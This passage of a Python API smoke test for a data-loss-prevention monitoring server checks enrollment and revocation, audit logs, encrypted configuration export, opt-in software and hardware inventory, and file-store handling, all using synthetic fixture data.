        title_rows = call("GET", params("/events", deviceId=device["deviceId"], account="caption-exact-fixture"), actor="analyst")
        expect(len(title_rows) == len(rejected_titles) and all("windowTitle" not in row["context"] for row in title_rows),
               "near matches, wrong source or action and typed scalars cannot bypass exact title approval")

        call("POST", "/devices/" + device["deviceId"] + "/revoke", actor="admin", status=204)
        call("GET", "/device/policy", key=key, status=401)
        call("GET", "/windows-deployment/assignment", key=next_key["token"], status=401)
        audit = call("GET", "/audit", actor="owner")
        expect({"view_material", "export_case", "revoke_device", "search_timeline_subjects"} <= {row["action"] for row in audit},
               "administrative and evidence audit")
        phrase = "Synthetic configuration archive passphrase"
        policy_groups = {policy["group"] for policy in call("GET", "/policies", actor="owner")}
        config = call("POST", "/configuration/export", actor="owner", data={"passphrase": phrase}, binary=True)
        expect(config.startswith(b"DLPcfg1") and b"Synthetic trials" not in config, "encrypted configuration")
        restore = dict(passphrase=phrase, content=base64.b64encode(config).decode())
        call("POST", "/configuration/import", actor="owner", status=400,
             data=dict(restore, passphrase="Synthetic incorrect passphrase"))
        restored = call("POST", "/configuration/import", actor="owner", data=restore)
        expect(restored["organization"] == "Synthetic trials" and restored["policies"] == len(policy_groups), "portable configuration")
        group = "Inventory Trial"
        token = call("POST", "/enrollment-tokens", actor="admin", data={"group": group})["token"]
        inventory_device = call("POST", "/enroll", data=dict(enrollment, token=token, hostname="inventory-client"))
        inventory_key = inventory_device["deviceToken"]
        snapshot = dict(snapshotId=str(uuid.uuid4()), collectedAt=dt.datetime.now(dt.timezone.utc).isoformat(),
                        items=[dict(name="Synthetic Editor", publisher="Synthetic Publisher", version="1.2.3")])
        snapshot["items"].extend(dict(name="Synthetic Reader", publisher="Demo", version=v) for v in ("1.10", "1.2"))
        call("POST", "/device/software-inventory", key=inventory_key, data=snapshot, status=403)
        call("POST", "/policies", actor="admin", data=dict(enabled=True, categories=["software-inventory"],
             group=group, applications=[], description="Explicit synthetic inventory policy"))
        expect(call("POST", "/device/software-inventory", key=inventory_key, data=snapshot)["accepted"], "opt-in inventory")
        expect(call("POST", "/device/software-inventory", key=inventory_key, data=snapshot)["duplicate"], "inventory retry")
        call("GET", "/fleet/software", actor="analyst", status=403)
        inventory = call("GET", "/fleet/software?q=editor&group=Inventory%20Trial", actor="admin")
        expect(inventory["total"] == 1 and inventory["items"][0]["devices"] == 1, "software inventory filters")

        for page, version in enumerate(("1.10", "1.2"), 1):
            query = params("/fleet/software", sort="version", direction="desc", q="Reader", group=group, size=1, page=page)
            expect(call("GET", query, actor="admin")["items"][0]["version"] == version, "app versions across pages")

        hardware_endpoint = "/device/hardware-inventory"
        hardware_card = "/fleet/devices/" + inventory_device["deviceId"] + "/hardware"
        taken = dt.datetime.now(dt.timezone.utc)
        hardware = dict(snapshotId=str(uuid.uuid4()), collectedAt=taken.isoformat(), architecture="x64",
                        logicalCpuCount=4, memoryBytes=16 * 1024**3)
        call("POST", hardware_endpoint, key=inventory_key, data=hardware, status=403)
        expect(call("GET", hardware_card, actor="admin") == {"snapshot": None}, "hardware inventory is independently opt-in")
        call("POST", "/policies", actor="admin", data=dict(enabled=True,
             categories=["software-inventory", "hardware-inventory"], group=group, applications=[], description="Approved hardware"))
        call("POST", hardware_endpoint, key=inventory_key, data=dict(hardware, serialNumber="SYNTHETIC_IGNORED"), status=400)
        call("POST", hardware_endpoint, key=inventory_key, data=dict(hardware, logicalCpuCount=0), status=400)
        expect(call("POST", hardware_endpoint, key=inventory_key, data=hardware)["accepted"], "bounded hardware snapshot accepted")
        expect(call("POST", hardware_endpoint, key=inventory_key, data=hardware)["duplicate"], "hardware snapshot duplicates are harmless")
        call("POST", hardware_endpoint, key=inventory_key, status=409,
             data=dict(hardware, snapshotId=str(uuid.uuid4()), collectedAt=(taken - dt.timedelta(seconds=1)).isoformat()))
        call("GET", hardware_card, actor="analyst", status=403)
        snapshot_card = call("GET", hardware_card, actor="admin")["snapshot"]
        expect(set(snapshot_card) == {"architecture", "logicalCpuCount", "memoryBytes", "collectedAt", "receivedAt"} and
               snapshot_card["memoryBytes"] == hardware["memoryBytes"] and snapshot_card["logicalCpuCount"] == 4,
               "hardware card returns only the approved dimensions and timestamps")
        newer = dict(hardware, snapshotId=str(uuid.uuid4()), collectedAt=(taken + dt.timedelta(seconds=1)).isoformat(),
                     logicalCpuCount=8)
        expect(call("POST", hardware_endpoint, key=inventory_key, data=newer)["accepted"] and
               call("GET", hardware_card, actor="admin")["snapshot"]["logicalCpuCount"] == 8,
               "latest hardware snapshot replaces the preceding snapshot")
        call("POST", "/policies", actor="admin", data=dict(enabled=True, categories=["software-inventory"], group=group,
             applications=[], description="Hardware stopped"))
        expect(call("GET", hardware_card, actor="admin") == {"snapshot": None}, "hardware snapshot disappears after opting out")
        call("POST", hardware_endpoint, key=inventory_key, data=hardware, status=403)
        call("POST", "/devices/" + inventory_device["deviceId"] + "/revoke", actor="admin", status=204)
        call("POST", hardware_endpoint, key=inventory_key, data=hardware, status=401)
        verify_ai_control(call, enrollment)
        verify_fleet_hierarchy(call, enrollment)
        verify_rule_builder_and_incidents(call, enrollment)
        verify_reports_notifications_and_retention(call)
        terminal_group = "Terminal Scope"
        call("POST", "/policies", actor="admin", data=dict(enabled=True, categories=["application"],
             group=terminal_group, applications=["synthetic.exe"], description="Synthetic terminal profiles"))
        terminal_devices = {}
        for hostname in ("terminal-a", "terminal-b"):
            token = call("POST", "/enrollment-tokens", actor="admin", data={"group": terminal_group})["token"]
            registered = call("POST", "/enroll", data=dict(enrollment, token=token, hostname=hostname))
            terminal_event = dict(item, id=str(uuid.uuid4()), account="terminal-user",
                                  context={"application": "synthetic.exe", "seconds": "1"})
            expect(call("POST", "/device/events", key=registered["deviceToken"],
                        data={"events": [terminal_event]})["accepted"] == 1, "terminal profile event accepted")
            terminal_devices[hostname] = (registered["deviceId"], terminal_event["id"])
        related_accounts = call("GET", params("/events/related", account="terminal-user"), actor="analyst")
        expect({row["hostname"] for row in related_accounts["devices"]} == set(terminal_devices) and
               {row["events"] for row in related_accounts["devices"]} == {1},
               "account search lists every terminal machine with its event count")
        selected_device, selected_event = terminal_devices["terminal-a"]
        scoped = call("GET", params("/events", account="terminal-user", subjectDeviceId=selected_device), actor="analyst")
        expect([row["id"] for row in scoped] == [selected_event], "account and machine select one terminal timeline")

        smb = dict(name="Synthetic SMB", kind="smb", username="demo",
                   address="smb://nas.example.org/share", password=" sample")
        call("POST", "/file-stores", actor="owner", status=400, data=smb)
        # Percent encoding expands the persisted URI beyond the raw input limit.
        smb.update(address="smb://storage.invalid/share/" + "/".join(["я" * 180] * 2),
                   password="synthetic-storage-example")
        profile_id = call("POST", "/file-stores", actor="owner", status=201, data=smb)["id"]
        profile_path = "/file-stores/" + profile_id
        call("PATCH", profile_path, actor="owner", status=400, data={"password": "sample "})
        check = call("POST", profile_path + "/check", actor="owner")
        expect(check["status"] == "error" and "списке разрешённых узлов" in check["message"],
               "long stored SMB address parses before the host policy check")
        catalog = call("GET", "/file-stores", actor="owner")
        expect(smb["password"] not in json.dumps(catalog), "SMB credentials stay private")
        call("DELETE", profile_path, actor="owner", status=204)
        store = call("POST", "/file-stores", actor="owner", status=201,
                     data=dict(name="Synthetic case files", kind="local", address="case-files"))
        store_id = store["id"]
        expect(call("POST", f"/file-stores/{store_id}/check", actor="owner")["status"] == "ok",
               "local file storage supports a write/read/delete probe")
        call("GET", "/file-stores", actor="analyst", status=403)
        call("PUT", "/file-store-assignments", actor="owner", status=204, data=dict(format="txt", storageId=store_id))
        def check_usage(originals, previous, pending):
            profiles = call("GET", "/file-stores", actor="owner")["profiles"]
            profile = next(p for p in profiles if p["id"] == store_id)
            expect((profile["originalCount"], profile["originalBytes"], profile["previousCount"],
                    profile["pendingCleanup"]) == (originals, originals * len(text), previous, pending),
                   "profile usage separates originals, previous copies and queued deletions")

        check_usage(0, 0, 0)
        external = call("POST", path + "/materials", actor="owner", status=201, upload=(document, ""))["id"]
        check_usage(1, 0, 0)
        call("PUT", "/file-store-assignments", actor="owner", status=204, data=dict(format="txt", storageId=None))
        files = {item["id"]: item for item in call("GET", path, actor="owner")["materials"]}
        expect(files[external]["storageId"] == store_id and files[unlinked["id"]]["storageId"] is None,
               "assignments route new files only")
        call("POST", path + "/materials/move", actor="analyst", status=403,
             data=dict(materialIds=[external], storageId=None))
        moved = call("POST", path + "/materials/move", actor="owner", data=dict(materialIds=[external], storageId=None))
        expect(moved["items"][0]["status"] == "moved", "material moves from local store to PostgreSQL")
        files = {item["id"]: item for item in call("GET", path, actor="owner")["materials"]}
        expect(files[external]["previousCopies"] == 1 and files[external]["storageId"] is None, "source is retained")
        check_usage(0, 1, 0)
        call("DELETE", f"/file-stores/{store_id}", actor="owner", status=409)
        call("GET", path + "/materials/" + external, actor="analyst", status=404)
        expect(call("GET", path + "/materials/" + external, actor="owner", binary=True) == text,
               "moving preserves the original and respects the revoked membership")
        cleaned = call("POST", path + "/materials/clean-sources", actor="owner", data=dict(materialIds=[external]))
        expect(cleaned["items"][0]["status"] == "cleaned", "explicitly confirm cleanup of the previous location")

        check_usage(0, 0, 1)
        verify_multiuser(call, analyst["username"])
        verify_keyboard_policy(call, enrollment)
        verify_detectors_and_presets(call, enrollment)
        verify_skud(call)
        verify_stealth_policy(call, enrollment)
        verify_watermark_conference(call, enrollment)
        verify_usb_mass_copy(call, enrollment)
        verify_catalog(call)
        verify_device_merge(call)
        verify_api_and_webhooks(call, enrollment, api.config.ca)
        verify_client_releases(call, api.config, directory)
        print("DLPsimple API: setup/MFA, registration, policy, subject lookup, timeline paging, case materials, OCR and exports passed.")


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--origin", required=True, help="HTTPS origin of a new synthetic instance")
    parser.add_argument("--ca", required=True, help="PEM certificate for the fixture")
    parser.add_argument("--bootstrap", required=True, help="Read bootstrap token from this file")
    parser.add_argument("--connect-to", help="curl host:port:connect-host:connect-port override")
    smoke(parser.parse_args())
